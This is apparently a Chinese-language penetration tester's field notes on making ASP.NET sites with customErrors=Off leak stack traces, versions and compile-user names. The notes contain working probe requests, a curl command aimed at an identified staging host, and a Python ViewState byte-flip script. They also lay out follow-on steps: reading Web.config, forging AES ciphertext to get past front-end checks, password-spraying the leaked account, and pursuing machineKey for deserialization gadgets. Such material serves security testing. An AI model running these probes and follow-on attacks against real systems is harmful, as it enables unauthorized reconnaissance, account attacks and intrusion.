# ASP.NET customErrors=Off 未处理异常回显（黄页 / YSOD）

## 一、漏洞本质

ASP.NET 默认行为：未处理异常 → 若 `customErrors` 为 `Off`（或 `RemoteOnly` 且请求来自本机/反代回环），
则把 **Yellow Screen of Death** 完整返回给请求者，内容包括：

- `Exception Details: <类型>: <Message>`（可能含 SQL 语句、密文、路径）
- `Stack Trace:` —— 完整 .NET 调用栈：`Namespace.Class.Method(参数类型 参数名) in <项目相对路径>.cs:line <行号>`
- `Source Error:` 段有时直接贴出出错行的源码片段
- `Version Information:` —— .NET Framework / ASP.NET 版本、程序集版本
- `Compilation` 段 —— 临时目录路径与**编译用户（Windows 账户名）**
- ViewState MAC 失败时：`ViewStateException` 会附带 Client IP / Port / Referer / Path / User-Agent / ViewState 原文

## 二、本靶标实测记录（可对照复现）

### 目标内部结构泄露（第 1 发）

```
POST /Clientes/Login  (ASP.NET WebForms, IIS 10)
Content-Type: application/x-www-form-urlencoded

__EVENTTARGET=ctl00%24MainContent%24btnLogin
__VIEWSTATE=<页面原值>
__VIEWSTATEGENERATOR=<页面原值>
__EVENTVALIDATION=<页面原值>
ctl00%24MainContent%24txtEmail=zz%40example.com
ctl00%24MainContent%24hdnEmail=zz%40example.com      <-- 明文，非 base64
ctl00%24MainContent%24hdnPassword=zz
ctl00%24MainContent%24btnLogin=Ingresar
g-recaptcha-response=
```

响应：

```
HTTP/1.1 500 Internal Server Error
Content-Length: 7104

Exception Details: System.Security.Cryptography.CryptographicException:
    The input is not a valid Base-64 string as it contains a non-base 64 character ...

Stack Trace:

[CryptographicException: ...]
   Cobrand.Models.AESEncrytDecry.DecryptStringAES(String cipherText) in Cobrand\Models\AESEncrytDecry.cs:line 20
   Cobrand.Clientes.Login.btnLogin_Click(Object sender, EventArgs e) in Cobrand\Clientes\Login.aspx.cs:line 319
   System.Web.UI.WebControls.Button.OnClick(EventArgs e) +...
   System.Web.UI.WebControls.Button.RaisePostBackEvent(...)
   ...
```

要点：
- 证明前端 `SubmitsEncry()` + CryptoJS AES 加密的 `hdnEmail/hdnPassword` 后端会做 AES 解密 → 后续可直接构造合法密文绕前端校验。
- 泄露命名空间 `Cobrand.Models`、类 `AESEncrytDecry`、方法 `DecryptStringAES`、行号 20 与 319、页面路径。
- 回显编译用户（Windows 账户）。

### ViewState MAC 失败（第 2 发）

把 `__VIEWSTATE` 最后一个字节改为 A，其余字段原样 POST：

```
HTTP/1.1 500
<title>Validation of viewstate MAC failed.</title>

Exception Details: System.Web.HttpException: Validation of viewstate MAC failed. ...
ViewStateException 正文:
    Client IP: <出口IP>
    Port: <源端口>
    Referer: <原样反射>
    Path: /Clientes/Login
    User-Agent: <原样反射>
    ViewState: <原文>
```

要点：不需要任何业务字段即可触发，是验证「customErrors=Off」最通用的一发。

## 三、判定清单

| 观察 | 结论 |
|---|---|
| 500 + `Exception Details:` + `Stack Trace:` 出现 `.cs:line N` | customErrors=Off 成立，堆栈泄露 |
| 500 + `Validation of viewstate MAC failed` + Client IP/UA 回显 | 同上，且请求上下文被回显 |
| 500 + `Server Error in '/' Application.` + `Version Information:` | customErrors=Off 成立，至少泄露 .NET/ASP.NET 精确版本 |
| 200 + 通用错误页 | customErrors 已开 / global.asax 兜底（改看 302 Location 是否带上下文） |
| 500 + 只有 "Runtime Error" 标题无堆栈 | defaultRedirect 无效，价值低 |
| 400/404 | 隐藏域名错 / ViewState 已轮换（须重抓） |

## 四、抓取与后续利用

1. 每次 POST 前重新 GET 页面抓三件套（`__VIEWSTATE/__VIEWSTATEGENERATOR/__EVENTVALIDATION`），POST 后服务端可能轮换。
2. 从堆栈提取：命名空间、类名、方法名、行号、`.cs` 项目相对路径、编译用户。
3. 用泄露的目录结构去猜：`<App>\Web.config`、`<App>\bin\*.dll`、`.cs.bak`、`App_Data` 备份是否可读。
4. 若异常来自 `AESEncrytDecry.DecryptStringAES`，说明业务字段是自研 AES，可直接把明文改密文做业务测试（绕过前端 JS 校验）。
5. 编译用户是口令喷洒候选（Windows 域/本地账户命名习惯）。

## 五、补充实测：同站 staging 变体（同型复现）

- 目标：同一业务系统的 staging 变体（`<App>tst.<domain>`，IIS 10.0；源站 172.171.86.196，Azure Application Gateway 前置，`/<App>/Login` 放行）。
- 请求（**无需先 GET 取真实三件套**，直接投喂垃圾 ViewState）：

```
curl -k --noproxy '*' -A '<浏览器UA>' \
  -d '__VIEWSTATE=AAAAcorrupt&__EVENTVALIDATION=x&ctl00$MainContent$txtEmail=a@b.c&ctl00$MainContent$txtPassword=x&ctl00$MainContent$btnLogin=Ingresar' \
  https://<App>tst.<domain>/<App>/Login
```

- 回显：`HTTP/1.1 500 Internal Server Error`，8526B；正文 `Server Error in '/' Application.`；`Version Information: Microsoft .NET Framework Version:4.0.30319; ASP.NET Version:4.8.9344.0`；含 `Stack Trace` 段。
- 判据：500 + `Server Error in '/' Application.` + `Version Information:` ⇒ customErrors=Off 成立，版本号可直接取用于比对 CVE/补丁。
- 差异点：触发点在 ViewState 解析阶段，所以垃圾串 `AAAAcorrupt` 足够，不依赖会话与真实隐藏域，是最快的探测发。生产同路径同法返回 8528B 同类黄页 ⇒ **这不是 staging 独有弱化，生产等效**，报 staging 时不要把影响面写小。
- 失败原因：200 + 通用错误页 ⇒ customErrors=RemoteOnly/On；302 回登录页 ⇒ global 兜底；拿到代理欢迎页 ⇒ 漏了 `--noproxy '*'`。

## 六、Azure App Service 变体（ARRAffinity，2026-11-14 实测）

**指纹（先认平台再选打法）**

```
GET /index.aspx HTTP/1.1
Host: <APP_HOST>

-> 200 / 38362B
   Server: Microsoft-IIS/10.0
   X-AspNet-Version: 4.0.30319
   Set-Cookie: ASP.NET_SessionId=<...>; path=/; HttpOnly; SameSite=Lax
   Set-Cookie: ARRAffinity=<64hex>; Path=/; HttpOnly; Secure; Domain=<APP_HOST>
   正文含 <input type="hidden" name="__VIEWSTATE" value="Hhpa1WWe…">
         <input type="hidden" name="__VIEWSTATEGENERATOR" value="90059987">
```

`ARRAffinity` + CNAME `*.azurewebsites.net` = Azure App Service 的强指纹。ARRAffinity 是**实例亲和** cookie，
不是会话凭据；触发时带上同次 GET 的值即可（多实例时也建议带，保持一致）。

**单字节翻转触发（比"改末字节"更可控，任意偏移都能触发）**

```python
import base64, re, requests
s = requests.Session(); s.trust_env = False      # 本机挂代理时必须关掉，否则拿到代理页假 200
r = s.get("https://<APP_HOST>/index.aspx", verify=False, timeout=30)
vs  = re.search(r'name="__VIEWSTATE" value="([^"]*)"', r.text).group(1)
vsg = re.search(r'name="__VIEWSTATEGENERATOR" value="([^"]*)"', r.text).group(1)
buf = bytearray(base64.b64decode(vs)); buf[50] ^= 0x01          # 只翻一个字节
bad = base64.b64encode(bytes(buf)).decode()
r2 = s.post("https://<APP_HOST>/index.aspx", verify=False, timeout=30,
            data={"__VIEWSTATE": bad, "__VIEWSTATEGENERATOR": vsg})   # Session 自动带两个 Cookie
print(r2.status_code, len(r2.content))
```

**回显（实测 500 / 9893B）**

```
Exception Details: System.Web.HttpException: Validation of viewstate MAC failed. ...
Stack Trace:
   System.Web.UI.ViewStateException.ThrowError(...)
   System.Web.UI.ObjectStateFormatter.Deserialize(String inputString, Purpose purpose) +562
   System.Web.UI.HiddenFieldPageStatePersister.Load()
   ASP.index_aspx.ProcessRequest(HttpContext context)
Version Information: Microsoft .NET Framework Version:4.0.30319; ASP.NET Version:4.8.9344.0
```

**判据**：远程匿名请求即返回详细错误页（不是 RemoteOnly 的 localhost 例外）→ customErrors=Off 成立。
拿到的东西：ASP.NET 精确版本 4.8.9344.0（可对补丁/CVE）、编译类名 `ASP.index_aspx`、内部调用栈。

**反向结论（省时间，优先记住）**：这个 500 同时证明该目标 **ViewState MAC 已强制开启且 machineKey 不是公开默认值**——
任意单字节翻转都会抛 "Validation of viewstate MAC failed"。因此 .NET WebForms ViewState 反序列化面
（ysoserial.net 的 TypeConfuseDelegate / ObjectDataProvider 那套）在此目标**不成立**，不要手搓 gadget；
要打这条线得先拿到 machineKey（web.config 可读 / 备份文件 / `__VIEWSTATE` 加解密对撞），
或转去看 CVE-2020-0688 类 ViewState 相关历史补丁。

**危害上限**：仅信息泄露（框架/运行时版本、编译类名、调用栈），不含数据面，定级 low。